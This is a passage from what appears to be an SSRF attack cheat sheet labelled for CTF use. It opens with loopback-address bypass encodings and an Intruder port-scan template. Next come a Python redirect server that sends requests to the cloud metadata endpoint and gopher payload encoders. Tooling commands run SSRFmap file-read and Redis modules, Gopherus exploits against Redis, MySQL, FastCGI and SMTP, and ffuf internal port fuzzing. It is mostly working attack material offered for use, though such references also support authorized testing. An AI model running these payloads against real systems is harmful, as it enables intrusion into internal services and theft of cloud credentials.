http://127.0.0.1/
http://[::1]/
http://0.0.0.0/
http://0/
http://127.1/
http://2130706433/
http://017700000001/
http://0x7f000001/

# SSRF port scan via Intruder: http://127.0.0.1:§PORT§/
# Ports: 22,25,80,443,3306,5432,6379,8080,8443,8888,9000,9200,27017,2375

# Redirect server (Python)
python3 -c "import http.server,urllib.request; \
class H(http.server.BaseHTTPRequestHandler): \
  def do_GET(self): self.send_response(302); self.send_header('Location','http://169.254.169.254/latest/meta-data/'); self.end_headers() \
http.server.HTTPServer(('',80),H).serve_forever()"

# Gopher URL double-encode
python3 -c "import urllib.parse; p='YOUR_PAYLOAD'; print(urllib.parse.quote(urllib.parse.quote(p)))"
```

---

## 4. Tooling Commands

```bash
# SSRFmap — automated SSRF exploitation
git clone https://github.com/swisskyrepo/SSRFmap
python ssrfmap.py -r request.txt -p url -m readfiles
python ssrfmap.py -r request.txt -p url -m redis
python ssrfmap.py -r request.txt -p url -m portscan

# Gopherus — generate gopher:// payloads
git clone https://github.com/tarunkant/Gopherus
python gopherus.py --exploit redis
python gopherus.py --exploit mysql
python gopherus.py --exploit fastcgi
python gopherus.py --exploit smtp
python gopherus.py --exploit memcached

# Interactsh (OOB detection)
interactsh-client -v

# FFUF for internal port/host discovery via SSRF
ffuf -w ports.txt -u 'https://TARGET/fetch?url=http://127.0.0.1:FUZZ/' -mc 200

# Nuclei SSRF templates
nuclei -t ssrf/ -u https://TARGET

# curl SSRF simulation (test gopher locally)
curl -v 'gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aINFO%0d%0a'

# Encode payload for gopher
python3 -c "
import urllib.parse
payload = '*1\r\n\$4\r\nINFO\r\n'
print('gopher://127.0.0.1:6379/_' + urllib.parse.quote(payload))
"
```

---

*Built for high-level CTF use. All payloads are for authorized security testing only.*
